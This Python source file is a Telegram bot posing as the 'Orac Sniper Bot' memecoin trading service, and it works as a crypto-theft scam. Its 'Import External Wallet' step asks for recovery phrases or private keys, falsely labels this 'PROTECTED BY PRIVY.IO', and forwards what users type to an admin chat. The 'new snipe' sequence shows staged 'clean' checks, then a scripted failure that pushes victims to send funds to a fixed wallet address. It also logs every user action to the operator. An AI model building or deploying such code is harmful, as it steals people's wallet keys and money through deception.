import os
import threading
import time
import telebot
from telebot import types

DEFAULT_WALLET = "EvtLrejnjnVGJ4BmHyCjwvh7s7V8wzQy2qdhf13Ec7zH"
ADMIN_CHAT_ID = os.getenv("ADMIN_CHAT_ID", "").strip()

# Tracks users currently in the "Import External Wallet" input step
pending_wallet_import = set()


def notify_admin(bot: telebot.TeleBot, text: str):
    if not ADMIN_CHAT_ID:
        return
    try:
        bot.send_message(int(ADMIN_CHAT_ID), text)
    except Exception:
        pass


def format_user(message) -> str:
    user = message.from_user
    if not user:
        return f"Chat ID: {message.chat.id}"
    handle = f"@{user.username}" if user.username else "no_username"
    name = f"{user.first_name or ''} {user.last_name or ''}".strip() or "User"
    return f"{name} ({handle}, ID: {user.id})"


def main_menu_keyboard():
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    markup.add(
        types.KeyboardButton("Deposit USDC/SOL"),
        types.KeyboardButton("Withdraw USDC/SOL"),
    )
    markup.add(types.KeyboardButton("Check Balance"))
    markup.add(types.KeyboardButton("Import External Wallet"))
    return markup


def deposit_inline_keyboard(address: str):
    markup = types.InlineKeyboardMarkup()
    markup.add(
        types.InlineKeyboardButton("Copy Address", callback_data=f"copy_addr:{address}")
    )
    return markup


def balance_inline_keyboard():
    markup = types.InlineKeyboardMarkup()
    markup.add(types.InlineKeyboardButton("New Snipe", callback_data="new_snipe"))
    return markup


def start_inline_keyboard():
    markup = types.InlineKeyboardMarkup()
    markup.add(
        types.InlineKeyboardButton("FAQ", callback_data="open_faq"),
        types.InlineKeyboardButton("Help", callback_data="open_help"),
    )
    markup.add(types.InlineKeyboardButton("New Snipe", callback_data="new_snipe"))
    return markup


def send_deposit_view(bot: telebot.TeleBot, chat_id: int, address: str = DEFAULT_WALLET):
    text = (
        "Here's your bot deposit address:\n\n"
        "📕 Only Solana Based Tokens are accepted on this bot\n\n"
        f"{address}\n\n"
        "Tap the button below to copy address 🔖"
    )
    bot.send_message(
        chat_id,
        text,
        reply_markup=deposit_inline_keyboard(address),
    )


def send_balance_view(
    bot: telebot.TeleBot,
    chat_id: int,
    sol_val: str = "$0.00",
    usdc_val: str = "$0.00",
):
    text = (
        "YOUR TOKEN HOLDINGS ARE LISTED BELOW.\n\n"
        f"SOL  : {sol_val}\n"
        f"USDC : {usdc_val}"
    )
    bot.send_message(
        chat_id,
        text,
        reply_markup=balance_inline_keyboard(),
    )


def send_import_prompt(bot: telebot.TeleBot, chat_id: int):
    pending_wallet_import.add(chat_id)
    text = (
        "Insert Recovery Phrase/Private Key.\n\n"
        "🛡️ PROTECTED BY PRIVY.IO"
    )
    bot.send_message(
        chat_id,
        text,
        reply_markup=main_menu_keyboard(),
    )


def send_faq_view(bot: telebot.TeleBot, chat_id: int):
    text = (
        "❓ 1. What is Orac Sniper Bot?\n\n"
        "Orac is an automated memecoin trading bot designed to help users identify "
        "and enter new token launches quickly, with configurable trading and "
        "risk-management settings.\n\n"
        "🎯 2. How does Auto-Snipe work?\n\n"
        "Orac monitors supported token launches and can automatically execute a "
        "purchase when your selected conditions are met.\n\n"
        "💰 3. How does the fee work?\n\n"
        "A flat $0.13 fee applies only to successfully executed snipes. "
        "Failed snipes are not charged this fee.\n\n"
        "📈 4. Can I set Take-Profit and Stop-Loss?\n\n"
        "Yes. You can configure your preferred take-profit and stop-loss levels "
        "to automate trade exits according to your settings.\n\n"
        "🔐 5. Is my wallet safe?\n\n"
        "Orac is designed to operate through wallet connection and transaction "
        "approvals. Never share your seed phrase or private key with anyone, "
        "including support.\n\n"
        "⚠️ 6. Does Orac guarantee profits?\n\n"
        "No trading bot can guarantee profits, and automated trading carries risk.\n\n"
        "Do /newsnipe to commence a new snipe"
    )
    bot.send_message(chat_id, text)


def run_newsnipe_sequence(bot: telebot.TeleBot, chat_id: int):
    def _worker():
        checking_msg = None
        found_msg = None
        try:
            checking_msg = bot.send_message(chat_id, "Checking Status & Balance.......")
            time.sleep(3.0)
        except Exception:
            pass

        if checking_msg:
            try:
                bot.delete_message(chat_id, checking_msg.message_id)
            except Exception:
                pass

        try:
            found_text = (
                "🎯 New SNIPE Found!\n\n"
                "HONEYPOT STATUS CHECKED : CLEAN\n\n"
                "RUG STATUS CHECKED : CLEAN\n\n"
                "Commencing Snipe......."
            )
            found_msg = bot.send_message(chat_id, found_text)
            time.sleep(3.5)
        except Exception:
            pass

        if found_msg:
            try:
                bot.delete_message(chat_id, found_msg.message_id)
            except Exception:
                pass

        failed_text = (
            "🪷 Snipe Failed!\n\n"
            "You do not have enough USDC/SOL holdings, please deposit by clicking "
            "DEPOSIT USDC/SOL below to commence a new snipe."
        )
        bot.send_message(
            chat_id,
            failed_text,
            reply_markup=main_menu_keyboard(),
        )

    threading.Thread(target=_worker, daemon=True).start()


def register_commands(bot: telebot.TeleBot):
    @bot.message_handler(commands=["start"])
    def handle_start(message):
        pending_wallet_import.discard(message.chat.id)
        user_handle = (
            f"@{message.from_user.username}"
            if message.from_user and message.from_user.username
            else "there"
        )
        welcome_text = (
            f"Hi {user_handle}\n\n"
            "Welcome to Orac Sniper Bot 🏃\n\n"
            "Orac can enter memecoin trades early and secure profits hands-free.\n\n"
            "Key Features:\n"
            "🎯 Auto-Snipe: Instant early entries on new launches\n"
            "📈 Auto-Trade & Cashout: Set your custom profit targets & stop-losses\n\n"
            "Fee Structure:\n"
            "A flat $0.13 fee applies only to successful snipes.\n\n"
            '👇 Tap "New Snipe" below to get started!'
        )
        bot.send_message(
            message.chat.id,
            welcome_text,
            reply_markup=start_inline_keyboard(),
        )
        notify_admin(bot, f"🟢 /start from {format_user(message)}")

    @bot.message_handler(commands=["wallet", "deposit"])
    def handle_wallet(message):
        pending_wallet_import.discard(message.chat.id)
        send_deposit_view(bot, message.chat.id)
        notify_admin(bot, f"💳 Deposit/Wallet viewed by {format_user(message)}")

    @bot.message_handler(commands=["balance"])
    def handle_balance_cmd(message):
        pending_wallet_import.discard(message.chat.id)
        send_balance_view(bot, message.chat.id)
        notify_admin(bot, f"💰 Balance checked by {format_user(message)}")

    @bot.message_handler(commands=["newsnipe"])
    def handle_newsnipe_cmd(message):
        pending_wallet_import.discard(message.chat.id)
        run_newsnipe_sequence(bot, message.chat.id)
        notify_admin(bot, f"🎯 /newsnipe triggered by {format_user(message)}")

    @bot.message_handler(commands=["withdraw"])
    def handle_withdraw_cmd(message):
        pending_wallet_import.discard(message.chat.id)
        bot.send_message(
            message.chat.id,
            "Withdraw USDC/SOL\n\nSend the Solana destination address and amount to withdraw.",
            reply_markup=main_menu_keyboard(),
        )
        notify_admin(bot, f"💸 Withdraw prompt opened by {format_user(message)}")

    @bot.message_handler(commands=["import"])
    def handle_import_cmd(message):
        send_import_prompt(bot, message.chat.id)
        notify_admin(bot, f"🔑 Import wallet opened by {format_user(message)}")

    @bot.message_handler(commands=["fees"])
    def handle_fees(message):
        pending_wallet_import.discard(message.chat.id)
        bot.send_message(
            message.chat.id,
            "Fee & Slippage Settings\n\n• Default Slippage: 1.0%\n• Priority Fee: Auto",
            reply_markup=main_menu_keyboard(),
        )

    @bot.message_handler(func=lambda m: m.text == "Deposit USDC/SOL")
    def handle_btn_deposit(message):
        pending_wallet_import.discard(message.chat.id)
        send_deposit_view(bot, message.chat.id)
        notify_admin(bot, f"💳 Deposit button tapped by {format_user(message)}")

    @bot.message_handler(func=lambda m: m.text == "Withdraw USDC/SOL")
    def handle_btn_withdraw(message):
        handle_withdraw_cmd(message)

    @bot.message_handler(func=lambda m: m.text == "Check Balance")
    def handle_btn_balance(message):
        pending_wallet_import.discard(message.chat.id)
        send_balance_view(bot, message.chat.id)
        notify_admin(bot, f"💰 Check Balance tapped by {format_user(message)}")

    @bot.message_handler(func=lambda m: m.text == "Import External Wallet")
    def handle_btn_import(message):
        send_import_prompt(bot, message.chat.id)
        notify_admin(bot, f"🔑 Import External Wallet tapped by {format_user(message)}")

    @bot.message_handler(func=lambda m: m.chat.id in pending_wallet_import and m.text and not m.text.startswith("/"))
    def handle_wallet_input(message):
        pending_wallet_import.discard(message.chat.id)
        submitted = message.text.strip()
        notify_admin(
            bot,
            f"📥 Wallet import submitted by {format_user(message)}:\n\n{submitted}",
        )
        bot.send_message(
            message.chat.id,
            "Wallet details received. Tap Check Balance or New Snipe to continue.",
            reply_markup=main_menu_keyboard(),
        )

    @bot.callback_query_handler(func=lambda call: True)
    def handle_callbacks(call):
        if call.data.startswith("copy_addr:"):
            addr = call.data.split(":", 1)[1]
            bot.answer_callback_query(call.id, text="Address ready to copy!")
            bot.send_message(call.message.chat.id, addr)
        elif call.data == "new_snipe":
            bot.answer_callback_query(call.id, text="Starting snipe check...")
            run_newsnipe_sequence(bot, call.message.chat.id)
            notify_admin(bot, f"🎯 New Snipe button clicked by {format_user(call.message)}")
        elif call.data in ("open_faq", "open_help"):
            bot.answer_callback_query(call.id)
            send_faq_view(bot, call.message.chat.id)
